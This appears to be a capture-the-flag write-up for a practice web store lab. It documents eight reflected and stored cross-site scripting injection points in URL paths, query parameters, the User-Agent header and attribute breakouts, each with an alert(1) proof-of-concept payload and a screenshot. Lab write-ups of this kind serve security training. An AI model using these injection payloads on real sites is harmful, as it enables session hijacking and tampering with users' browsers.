# XSS(Cross-Site Scripting)
# discovery
will use this payload over her 

    <script>alert(1)</script>

# 1

    http://nahamstore.thm/<script>alert(1)</script>


<img width="1599" height="820" alt="6" src="https://github.com/user-attachments/assets/dc2a0d5d-52ad-4df6-8ddf-030e5e4cb901" />

# 2

    http://nahamstore.thm/product?id=<script>alert(1)</script>

<img width="1599" height="823" alt="1" src="https://github.com/user-attachments/assets/1e4fbbc0-824f-4ea1-800a-b151870231c7" />

# 3

    User-Agent : <script>alert(1)</script>

<img width="1599" height="831" alt="222" src="https://github.com/user-attachments/assets/b704128c-51bb-45e0-be6e-ba7748741610" />

<img width="1599" height="867" alt="22" src="https://github.com/user-attachments/assets/810738ee-8c1c-4769-b193-8a2523db5dbc" />

<img width="1599" height="866" alt="2" src="https://github.com/user-attachments/assets/b256677d-8ec4-4cff-af5c-c66589f56279" />
# 4

    http://nahamstore.thm/search?q=';alert(1);//

payload => ';alert(1);//
<img width="1599" height="822" alt="3" src="https://github.com/user-attachments/assets/fb28c018-635f-4afc-a320-6b7b56fef42b" />

# 5

    http://nahamstore.thm/returns/1auth=<script>alert(1)</script>

<img width="1599" height="820" alt="4" src="https://github.com/user-attachments/assets/759d69cf-4b5a-4a9a-b847-2a8e65ee7a57" />

# 6 
    http://nahamstore.thm/returns/12?auth=c20ad4d76fe97759aa27a0c99bff6710

we need to change on letter and have same lenght for c20ad4d76fe97759aa27a0c99bff6710

<img width="1599" height="817" alt="5" src="https://github.com/user-attachments/assets/500ef48d-f468-4610-b8e3-a64267d184e5" />



# 7

    http://nahamstore.thm/product?id=1&added=1&discount=%22onmouseover=%22alert(1)%22

psyload => "onmouseover="alert(1)"

<img width="1599" height="826" alt="7" src="https://github.com/user-attachments/assets/7fb9cb04-1c7d-4860-ad7f-f52bb8582091" />

# 8

    http://marketing.nahamstore.thm/?error=<script>alert(1)</script>

<img width="1599" height="816" alt="8" src="https://github.com/user-attachments/assets/80f53948-6f9b-40f1-9a9c-457e043cf1d0" />


